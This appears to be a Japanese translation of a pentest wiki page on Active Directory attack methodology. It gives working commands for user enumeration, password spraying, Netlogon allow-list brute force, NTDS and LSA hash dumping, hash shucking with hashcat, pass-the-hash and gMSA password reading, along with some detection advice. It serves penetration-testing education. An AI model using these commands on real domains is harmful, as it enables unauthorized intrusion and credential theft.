# <span class="translation-source-anchor" id="active-directory-methodology"></span>Active Directoryの方法論

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>基本概要

**Active Directory**は基盤となるテクノロジーであり、**ネットワーク管理者**がネットワーク内の**ドメイン**、**ユーザー**、**オブジェクト**を効率的に作成、管理できるようにします。拡張性を考慮して設計されており、多数のユーザーを管理しやすい**グループ**や**サブグループ**に整理するとともに、さまざまなレベルで**アクセス権**を制御できます。

**Active Directory**の構造は、**ドメイン**、**ツリー**、**フォレスト**の3つの主要な階層で構成されています。**ドメイン**は、共通のデータベースを共有する**ユーザー**や**デバイス**などのオブジェクトの集合です。**ツリー**は、共通の構造で結び付けられたこれらのドメインのグループです。また、**フォレスト**は複数のツリーの集合であり、**信頼関係**を通じて相互に接続され、組織構造の最上位の階層を形成します。これらの各階層で、特定の**アクセス権**や**通信権限**を指定できます。

**Active Directory**の主な概念には、次のものがあります。

1. **ディレクトリ** – Active Directoryオブジェクトに関するすべての情報を格納します。
2. **オブジェクト** – ディレクトリ内のエンティティを指し、**ユーザー**、**グループ**、**共有フォルダー**などが含まれます。
3. **ドメイン** – ディレクトリオブジェクトを格納するコンテナーです。1つの**フォレスト**内に複数のドメインを共存させることができ、それぞれが独自のオブジェクト群を管理します。
4. **ツリー** – 共通のルートドメインを共有するドメインのグループです。
5. **フォレスト** – Active Directoryの組織構造における最上位の階層で、複数のツリーから構成され、それらの間には**信頼関係**があります。

**Active Directory Domain Services (AD DS)** には、ネットワーク内の一元管理と通信に不可欠なさまざまなサービスが含まれています。これらのサービスは次のとおりです。

1. **ドメインサービス** – データストレージを一元化し、**ユーザー**と**ドメイン**間のやり取りを管理します。これには**認証**機能と**検索**機能が含まれます。
2. **証明書サービス** – 安全な**デジタル証明書**の作成、配布、管理を行います。
3. **ライトウェイトディレクトリサービス** – **LDAPプロトコル**を介して、ディレクトリ対応アプリケーションをサポートします。
4. **ディレクトリフェデレーションサービス** – 1回のセッションで複数のWebアプリケーションを利用するユーザーを認証するための**シングルサインオン**機能を提供します。
5. **権利管理** – 著作物の不正な配布や使用を規制し、著作権で保護されたコンテンツの保護を支援します。
6. **DNSサービス** – **ドメイン名**の解決に不可欠です。

詳しい説明については、こちらをご覧ください: [**TechTerms - Active Directoryの定義**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Kerberos認証**

**ADを攻撃する**方法を学ぶには、**理解**する必要があります。**Kerberos認証プロセス**を十分に。\
[**まだ仕組みがわからない場合は、このページをお読みください。**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>チートシート

ADで列挙／悪用できるコマンドをすばやく確認するには、[https://wadcoms.github.io/](https://wadcoms.github.io)をたくさん用意しておくとよいでしょう。

> [!WARNING]
> Kerberos通信では通常、クライアントが正しいSPNのチケットを取得できるように、**完全修飾ドメイン名（FQDN）が必要です**。IPアドレスでマシンにアクセスすると、KerberosではなくNTLMにフォールバックすることがよくあります。

## <span class="translation-source-anchor" id="active-directory-の-recon-認証情報セッションなし"></span><span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Active Directoryの偵察（認証情報／セッションなし）

AD環境にアクセスできても、認証情報やセッションがない場合は、次のことができます。

- **ネットワークに対してペンテストを行う：**
  - ネットワークをスキャンしてマシンや開いているポートを見つけ、**脆弱性の悪用**や、マシンからの**認証情報の抽出**を試みます（たとえば、[プリンターは非常に興味深い標的になることがあります](ad-information-in-printers.md)）。
  - DNSを列挙すると、ドメイン内の主要なサーバー（Web、プリンター、共有、VPN、メディアなど）に関する情報が得られることがあります。
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - 詳しくは、一般的な[**ペンテスト手法**](../../generic-methodologies-and-resources/pentesting-methodology.md)をご覧ください。
- **SMBサービスで匿名アクセスおよびGuestアクセスを確認する**（最新のWindowsバージョンでは機能しません）。
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - SMBサーバーの列挙方法について詳しくは、こちらをご覧ください。


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **LDAPを列挙する**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - LDAPの列挙方法について詳しくは、こちらをご覧ください（**匿名アクセスに特に注意してください**）。


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **ネットワークを汚染する**
  - 認証情報を収集する[**Responderを使ってサービスになりすます**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - [**リレー攻撃を悪用**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)してホストにアクセスする
  - **evil-S**を使って[**偽のUPnPサービス**](../../generic-methodologies-and-resources/pentesting-network/spoofing-ssdp-and-upnp-devices.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)を公開し、認証情報を収集する
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html)：
  - 社内文書、ソーシャルメディア、ドメイン環境内のサービス（主にWeb）、および公開情報からユーザー名や氏名を抽出します。
  - 従業員のフルネームがわかったら、さまざまなADの**ユーザー名の規則を**[**試してみましょう**](https://activedirectorypro.com/active-directory-user-naming-convention/)。よくある規則は、_名姓_、_名.姓_、_名姓_（それぞれ先頭3文字）、_名.姓_、_名の頭文字＋姓_、_名の頭文字.姓_、_姓名_、_姓.名_、_姓＋名の頭文字_、_姓.名の頭文字_、_ランダムな英字3文字と数字3桁_（abc123）です。
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>ユーザー列挙

- **匿名SMB/LDAP列挙：** [**SMBのペンテスト**](../../network-services-pentesting/pentesting-smb/index.html)と[**LDAPのペンテスト**](../../network-services-pentesting/pentesting-ldap.md)のページを確認してください。
- **Kerbruteによる列挙**：**無効なユーザー名が要求される**と、サーバーは**Kerberosエラー**コード _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_ を返すため、ユーザー名が無効だと判定できます。**有効なユーザー名**の場合は、**AS-REP応答内のTGT**、または _KRB5KDC_ERR_PREAUTH_REQUIRED_ エラーのいずれかが返されます。これはユーザーに事前認証が必要であることを示します。
- **MS-NRPCに対する認証なし**：ドメインコントローラー上のMS-NRPC（Netlogon）インターフェイスに対し、auth-level = 1（認証なし）を使用します。この手法では、MS-NRPCインターフェイスにバインドした後、資格情報なしでユーザーまたはコンピューターが存在するかを確認するために`DsrGetDcNameEx2`関数を呼び出します。[NauthNRPC](https://github.com/sud0Ru/NauthNRPC)ツールは、この種の列挙を実装しています。調査内容は[こちら](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)で確認できます。<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **OWA（Outlook Web Access）サーバー**

ネットワーク内にこのようなサーバーが見つかった場合は、**そのサーバーに対してユーザー列挙を実行**することもできます。たとえば、[**MailSniper**](https://github.com/dafthack/MailSniper)ツールを使用できます。

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> ユーザー名の一覧は[**こちらのGitHubリポジトリ**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names)と、もう一つのリポジトリ（[**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)）にあります。
>
> ただし、この前に実施したはずの偵察段階で、**会社で働いている人々の名前**を入手しておく必要があります。名前と姓を使って、[**namemash.py**](https://gist.github.com/superkojiman/11076951)スクリプトで有効と思われるユーザー名を生成できます。

### <span class="translation-source-anchor" id="netlogonの脆弱なチャネルのallow-list悪用onelogon"></span><span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Netlogonの脆弱なチャネルの許可リスト悪用（Onelogon）

DCに**Zerologon**のパッチを適用した後でも、明示的に許可リストに登録されたアカウントは、**旧式または脆弱なNetlogonセキュアチャネルの動作**によって依然として危険にさらされる可能性があります。危険な設定は、GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** または対応するレジストリ値 **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`** です。

この値は**SDDLセキュリティ記述子**です（[セキュリティ記述子](security-descriptors.md)を参照）。DACL内で該当するACEが付与されたアカウントまたはグループは、いずれも標的になり得ます。たとえば、`O:BAG:BAD:(A;;RC;;;WD)`は実質的に**Everyone**を許可リストに登録します。

実際のオペレーターの手順：

1. **許可リストに登録されたプリンシパルを特定する**には、**SYSVOL/GPO**と**稼働中のDCのレジストリ**の両方を確認します。
2. SDDL内で見つかったSIDを実際のADユーザーまたはコンピューターに**対応付け**、**DCのマシンアカウント**、**信頼アカウント**、その他の特権を持つマシンを優先します。
3. 許可リストに登録されたアカウントとして、**MS-NRPC / Netlogon認証**を繰り返し試行します。
4. 推測に成功したら、**Netlogonのパスワード設定**を悪用して標的アカウントのパスワードをリセットします（公開PoCでは空文字列に設定します）。<sup>[[9]](#references)[[10]](#references)</sup>

公開されている成果物による簡易トリアージ／ラボの例：

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- 有効な許可リストは**SYSVOL**、**レジストリ**、またはその両方に存在する可能性があるため、**スキャナー**が役立ちます。
- 脆弱なアカウントを特定した後は、**ドメイン管理者の権限が不要**である点から、エクスプロイトの手法そのものが重要です。
- **ドメイン コントローラーのマシンアカウント**（`DC$`など）が侵害されると、パスワードのリセットによって、より広範な**ADの乗っ取り**につながる経路が直接開かれる可能性があるため、特に危険です。
- **総当たり攻撃の実現可能性**はモードによって異なります。公開されている成果物には、ミートインザミドル方式、別のコンピューターアカウントが利用できる場合の**24ビット**総当たり攻撃、およびより低速な**32ビット**方式が記載されています。

検出／強化に関する注意事項：

- 許可リストポリシーを監査し、一時的かつ明示的に必要な互換性例外以外はすべて削除してください。
- DCの**System**イベント**5827/5828/5829/5830/5831**を監視し、脆弱なNetlogon接続が拒否、検出、またはポリシーによって明示的に許可されたことを確認してください。
- `VulnerableChannelAllowList`に含まれるアカウントは、レガシー依存関係が解消されるまで**高リスク**として扱ってください。

### <span class="translation-source-anchor" id="1つまたは複数のusernameが分かっている場合"></span><span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>1つまたは複数のユーザー名が分かっている場合

さて、有効なユーザー名はすでに分かっているものの、パスワードが分からない場合は、次を試してください：

- [**ASREPRoast**](asreproast.md)：ユーザーに属性 _DONT_REQ_PREAUTH_ が**設定されていない**場合、そのユーザーの**AS_REPメッセージを要求**できます。このメッセージには、ユーザーのパスワードから導出された値で暗号化されたデータが含まれます。
- [**パスワードスプレー**](password-spraying.md)：見つかったユーザーそれぞれに**よく使われるパスワード**を試してみましょう。弱いパスワードを使っているユーザーがいるかもしれません（パスワードポリシー!に注意してください）。
  - ユーザーのメールサーバーへのアクセスを試みるため、**OWAサーバーに対してスプレー攻撃**を行うこともできます。


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>LLMNR/NBT-NSポイズニング

**ネットワーク**上の一部のプロトコルを**ポイズニング**することで、クラック可能なチャレンジ**ハッシュ**を**取得**できる場合があります：


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>NTLMリレー

Active Directoryの列挙によって、ユーザー名、メール識別子や命名パターン、候補となるホスト、認証を強制できる可能性のあるサービスが得られます。その情報を使って、有効なNTLM[**リレー攻撃**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)と、AD環境への侵入経路の可能性を特定してください。

### <span class="translation-source-anchor" id="netexec-workspaceを活用したreconとrelay-postureの確認"></span><span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>NetExecのワークスペースを活用した偵察とリレー態勢の確認

- **`nxcdb`ワークスペース**を使い、AD偵察の状態を案件ごとに管理します。`workspace create <name>`プロトコルごとのSQLiteデータベースが`~/.nxc/workspaces/<name>`（smb/mssql/winrm/ldapなど）に作成されます。`proto smb|mssql|winrm`で表示を切り替え、収集したシークレットを`creds`で一覧表示できます。作業が終わったら、機密データを手動で削除してください：`rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- **`netexec smb <cidr>`** によるサブネットの簡易検出で、**ドメイン**、**OSビルド**、**SMB署名の要件**、**Null Auth**が確認できます。`(signing:False)`と表示されるメンバーは**リレー攻撃を受けやすく**、一方でDCでは多くの場合、署名が必須です。
- NetExecの出力から **/etc/hostsにホスト名を生成**して、ターゲット設定を簡単にします：

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- 署名によって**DCへのSMBリレーがブロックされている**場合も、**LDAP**の設定状況を調べましょう。`netexec ldap <dc>`は`(signing:None)`／チャネルバインディングが弱いことを示します。SMB署名が必須でもLDAP署名が無効なDCは、**SPNなしのRBCD**などの悪用に使える、依然として有効な**LDAPへのリレー**ターゲットです。

### <span class="translation-source-anchor" id="クライアント側のプリンターからの-credential-leak--ドメイン全体の-credential-一括検証"></span><span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>クライアント側のプリンターからの認証情報漏えい → ドメイン認証情報の一括検証

- プリンターやWebのUIでは、**マスクされた管理者パスワードがHTMLに埋め込まれている**ことがあります。ソースや開発者ツールを確認すると、平文（例：`<input value="<password>">`）が見つかり、Basic認証でスキャン／印刷リポジトリにアクセスできる場合があります。
- 取得した印刷ジョブには、ユーザーごとのパスワードが記載された**オンボーディング資料の平文**が含まれていることがあります。テスト時は対応関係を維持してください。<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>NTLM認証情報を盗む

**匿名ユーザーまたはゲストユーザー**で**他のPCや共有にアクセス**できる場合、（SCFファイルなどの）ファイルを**配置**できます。それが何らかの方法でアクセスされると、あなたに対するNTLM認証が**引き起こされる**ため、それを解読するための**NTLMチャレンジ**を**盗む**ことができます。


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>ハッシュ・シャッキングとNT候補攻撃

**ハッシュ・シャッキング**では、すでに持っているNTハッシュを、NTハッシュから直接キー素材が導出される、より処理の遅い別形式のパスワード候補として扱います。Kerberos RC4チケット、NetNTLMチャレンジ、キャッシュされた認証情報に対して長いパスフレーズを総当たりする代わりに、NTハッシュをHashcatのNT候補モードに入力します。すると、平文を知ることなく、パスワードの使い回しを検証できます。これは、現在および過去のNTハッシュを何千件も収集できるドメイン侵害の後に特に有効です。<sup>[[5]](#references)</sup>

次の場合にシャッキングを使います：

- DCSync、SAM／SECURITYダンプ、または認証情報保管庫からNTハッシュを集めており、他のドメインやフォレストでの使い回しを調べる必要がある。
- RC4ベースのKerberosデータ（`$krb5tgs$23$`、`$krb5asrep$23$`）、NetNTLMレスポンス、またはDCC／DCC2のデータを取得している。
- 解読不可能なほど長いパスフレーズの使い回しをすばやく実証し、直ちにPass-the-Hashへ移行したい。

この手法は、キーがNTハッシュではない暗号化タイプ（例：Kerberos etype 17／18 AES）には**機能しません**。ドメインでAESのみが強制されている場合は、通常のパスワードモードに戻す必要があります。

#### <span class="translation-source-anchor" id="nt-hash-コーパスの作成"></span><span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>NTハッシュコーパスの構築

- **DCSync／NTDS** – 履歴も含めて最大数のNTハッシュ（およびその以前の値）を取得するには、履歴オプション付きで`secretsdump.py`を使います：

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  履歴エントリがあると候補プールを大幅に広げられます。Microsoftはアカウントごとに最大24個の過去のハッシュを保存できるためです。NTDSシークレットの収集方法について詳しくは、こちらを参照してください：

{{#ref}}
dcsync.md
{{#endref}}

- **エンドポイントのキャッシュダンプ** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa`（またはMimikatzの`lsadump::sam /patch`）で、ローカルのSAM／SECURITYデータと、キャッシュされたドメインログオン（DCC／DCC2）を抽出できます。重複を削除し、同じ`nt_candidates.txt`リストにハッシュを追加します。
- **メタデータを記録** – 各ハッシュの取得元となったユーザー名／ドメインを記録しておきます（ワードリストに16進数しか含まれていなくても同様です）。ハッシュが一致すれば、Hashcatが候補を出力した時点で、どのプリンシパルがパスワードを使い回しているのかすぐに分かります。
- シャッキング時に一致する可能性を最大限に高めるには、同じフォレスト、または信頼関係のあるフォレストから候補を選びます。

#### <span class="translation-source-anchor" id="hashcatのnt-candidateモード"></span><span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>HashcatのNT候補モード

| ハッシュタイプ                                | パスワードモード | NT候補モード |
| ---------------------------------------- | ------------- | ----------------- |
| ドメインキャッシュ資格情報（DCC）          | 1100          | 31500             |
| ドメインキャッシュ資格情報 2（DCC2）       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Kerberos 5 etype 23 AS-REQ 事前認証      | 7500          | _N/A_             |
| Kerberos 5 etype 23 TGS-REP（Kerberoast） | 13100         | 35300             |
| Kerberos 5 暗号化タイプ 23 AS-REP               | 18200         | 35400             |

Notes:

- NT候補の入力は**生の32桁16進数のNTハッシュのままにする必要があります**。ルールエンジンを無効にしてください（`-r`は使わず、ハイブリッドモードも使用しない）。マングリングによって候補キーの素材が破損するためです。
- これらのモード自体が特に高速というわけではありませんが、NTLMのキー空間（M3 Maxで約30,000 MH/s）はKerberos RC4（約300 MH/s）の約100倍の速度です。厳選したNTリストをテストするほうが、低速な形式でパスワード空間全体を探索するよりはるかに低コストです。
- 常に**最新のHashcatビルド**（`git clone https://github.com/hashcat/hashcat && make install`）を使用してください。モード31500/31600/35300/35400は最近追加されたためです。<sup>[[7]](#references)</sup>
- 現在、AS-REQ事前認証用のNTモードはありません。また、AES etype（19600/19700）では、キーが生のNTハッシュではなくUTF-16LEパスワードからPBKDF2で導出されるため、平文パスワードが必要です。

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>例 – Kerberoast RC4（モード35300）

1. 低権限ユーザーを使って、対象SPNのRC4 TGSを取得します（詳細はKerberoastのページを参照してください）。

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. NTリストでチケットを解析します。

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcatは各NT候補からRC4キーを導出し、`$krb5tgs$23$...`のデータを検証します。一致すれば、サービスアカウントが既存のNTハッシュのいずれかを使用していることが確認できます。

3. すぐにPtHで横展開します。

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   必要であれば、後から`hashcat -m 1000 <matched_hash> wordlists/`を使って平文を復元することもできます。

#### <span class="translation-source-anchor" id="例--キャッシュされた認証情報mode-31600"></span><span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>例 – キャッシュされた資格情報（モード31600）

1. 侵害したワークステーションから、キャッシュされたログオン情報をダンプします。

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. 対象ドメインユーザーのDCC2行を`dcc2_highpriv.txt`にコピーして解析します。

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. 一致すると、リスト内ですでに判明しているNTハッシュが得られ、キャッシュユーザーがパスワードを使い回していることが確認できます。そのままPtHに使用するか（`nxc smb <dc_ip> -u highpriv -H <hash>`）、高速なNTLMモードでブルートフォースして文字列を復元します。

NetNTLMチャレンジレスポンス（`-m 27000/27100`）やDCC（`-m 31500`）にも、まったく同じ手順を適用できます。一致が見つかったら、リレーやSMB/WMI/WinRM経由のPtHを開始するか、オフラインでマスクやルールを使ってNTハッシュを再クラックできます。



## <span class="translation-source-anchor" id="認証情報セッションを使用したactive-directoryの列挙"></span><span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>認証情報／セッションを使ったActive Directoryの列挙

このフェーズでは、**有効なドメインアカウントの認証情報またはセッションを侵害している必要があります。** 有効な認証情報、またはドメインユーザーとしてのシェルがある場合でも、**先に挙げた方法で他のユーザーを侵害できる可能性は残っている**ことを忘れないでください。

認証済みの列挙を始める前に、**Kerberosのダブルホップ問題**について理解しておきましょう。


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>列挙

アカウントの侵害は、**ドメインを評価するうえで大きな前進**です。認証済みの**Active Directory列挙**が可能になるためです。

[**ASREPRoast**](asreproast.md)については、脆弱である可能性のあるユーザーをすべて特定でき、[**Password Spraying**](password-spraying.md)については、**すべてのユーザー名の一覧**を取得して、侵害したアカウントのパスワードや空のパスワード、新たに有望と思われるパスワードを試すことができます。

- [**CMDを使って基本的な偵察を行う**](../basic-cmd-for-pentesters.md#domain-info)ことができます。
- また、より目立たずに偵察するには、[**PowerShellを使う**](../basic-powershell-for-pentesters/index.html)こともできます。
- さらに、[**PowerViewを使う**](../basic-powershell-for-pentesters/powerview.md)と、より詳細な情報を取得できます。
- Active Directoryの偵察に使えるもう一つの優れたツールは[**BloodHound**](bloodhound.md)です。（使用する収集方法によっては）**あまり目立たないとは言えません**が、**それを気にしない**のであれば、ぜひ試してみてください。ユーザーがRDPできる場所や、他のグループへの経路などを見つけられます。
  - **その他の自動AD列挙ツール：** [**AD Explorer**](bloodhound.md#ad-explorer)**、** [**ADRecon**](bloodhound.md#adrecon)**、** [**Group3r**](bloodhound.md#group3r)**、** [**PingCastle**](bloodhound.md#pingcastle)。
- 興味深い情報が含まれている可能性がある[**ADのDNSレコード**](ad-dns-records.md)。
- ディレクトリの列挙に使える**GUIツール**として、**SysInternals** Suiteの**AdExplorer.exe**があります。
- **ldapsearch**でLDAPデータベースを検索し、_userPassword_ や _unixUserPassword_ フィールド、あるいはユーザーの _description_ や _info_ のメモから認証情報を探すこともできます。_info_ 内にある、ラベルのないパスワードらしき文字列は、あくまで候補にすぎません。用途と有効性を別途確認し、通常の列挙結果にはメモの内容を含めないでください。他の方法については、PayloadsAllTheThingsの[ADユーザーコメント内のパスワード](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment)を参照してください。
- 許可されている場合は、`\\<dc>\NETLOGON`または`\\<dc>\SYSVOL\<domain>\scripts`にある**アクセス可能な**ドメインのログオンスクリプトやドライブマッピングスクリプトを確認してください。[Microsoftのドキュメント](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller)では、NETLOGON共有がスクリプトディレクトリとして果たす役割が説明されています。まず名前を一覧表示し、その後、サイズを制限したうえで、関連性があり読み取り可能なスクリプトだけを調べてください。通常の列挙では、共有全体をダンプしたり、認証情報の値を出力したりしないでください。PowerShellで[`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring)を呼び出しても、スクリプトに保存されたリテラルなパスワードは**保護されません**。この呼び出しだけでは、シークレットがハードコードされているとは断定できません。実際の入力元をたどり、アカウント、認証情報の有効性、権限をそれぞれ別に確認してください。ドメインスクリプトはリモート共有のレビューであり、ローカルホストの列挙とは別のものです。
- **Linux**を使用している場合は、[**pywerview**](https://github.com/the-useless-one/pywerview)を使ってドメインを列挙することもできます。
- 次のような自動化ツールを試すこともできます。
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **すべてのドメインユーザーを抽出する**

  Windowsでは、ドメイン内のユーザー名をすべて簡単に取得できます（`net user /domain`、`Get-DomainUser`、または`wmic useraccount get name,sid`）。Linuxでは、次を使用できます。`GetADUsers.py -all -dc-ip 10.10.10.110 domain.com/username` または`enum4linux -a -u "user" -p "password" <DC IP>`

> この列挙セクションは短く見えますが、全体の中で最も重要な部分です。リンク（特にcmd、powershell、powerview、BloodHoundのリンク）を開き、ドメインの列挙方法を学んで、慣れるまで練習してください。評価の際、ここがDAへの道を見つけるか、何もできないと判断する重要な局面になります。

### <span class="translation-source-anchor" id="予測可能な事前作成コンピューターアカウント---gmsa-passwordへのアクセス"></span><span class="translation-source-anchor" id="predictable-pre-created-computer-accounts---gmsa-password-access"></span>予測可能な事前作成済みコンピューターアカウント -> gMSAパスワードへのアクセス

従来のドメイン参加用に準備されたコンピューターアカウントでは、予測可能な初期パスワードが残っている場合があります。NetExecの`pre2k`モジュールは、特徴的な`userAccountControl`値`4128`（`WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD`）を特定し、末尾の`$`を除いたコンピューター名の先頭14文字を使ってKerberos TGTを試みます。このUAC値は候補の選別に使い、**Pre-Windows 2000 Compatible Access**への所属だけでパスワードが弱いと判断しないでください。<sup>[[18]](#references)[[20]](#references)</sup>

認証済みLDAP列挙を使って候補をテストし、成功したTGTを保存します。`ALL=True`を指定すると、デフォルトの`4128`フィルターに該当するオブジェクト以外もテスト対象になります。<sup>[[18]](#references)</sup>

```bash
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k
netexec ldap dc.corp.local -u auditor -p 'Password!' -M pre2k -o ALL=True

# Validate a candidate explicitly with Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k
```

デフォルトまたはNTLMによるバインドに失敗しても、この発見が**無効**になるわけではありません。`-k`、DCに名前解決されるFQDN、KDCと同期した時刻を使ってテストしてください。モジュールの実行に成功すると、候補リストと取得したccacheが`~/.nxc/modules/pre2k/`以下に書き込まれます。<sup>[[18]](#references)[[20]](#references)</sup>

コンピューター主体を侵害した後は、そのネストされたグループメンバーシップと外向きの権限を確認してください。特に、gMSAの`msDS-GroupMSAMembership`セキュリティ記述子に記載された主体は、`msDS-ManagedPassword`を読み取れます。NetExecの`--gmsa`出力には、許可された主体が表示され、認証に使ったコンピューターが許可されている場合は現在のNTハッシュが返されます。<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Enumerate gMSAs and their password readers with the initial user
netexec ldap dc.corp.local -u auditor -p 'Password!' --gmsa

# Re-query as the compromised computer through Kerberos
netexec ldap dc.corp.local -u 'APP01$' -p app01 -k --gmsa
```

その後、復元したgMSAを他の認証情報と同様に評価します。pass-the-hashを試す前に、ローカルおよびドメインのグループメンバーシップ、ログオン権限、SPN、委任、到達可能なサービスを確認してください。このACLベースの取得経路は、KDSルートキーの侵害後に管理対象パスワードを導出する[Golden gMSA/dMSA](golden-dmsa-gmsa.md)とは異なります。<sup>[[20]](#references)</sup>

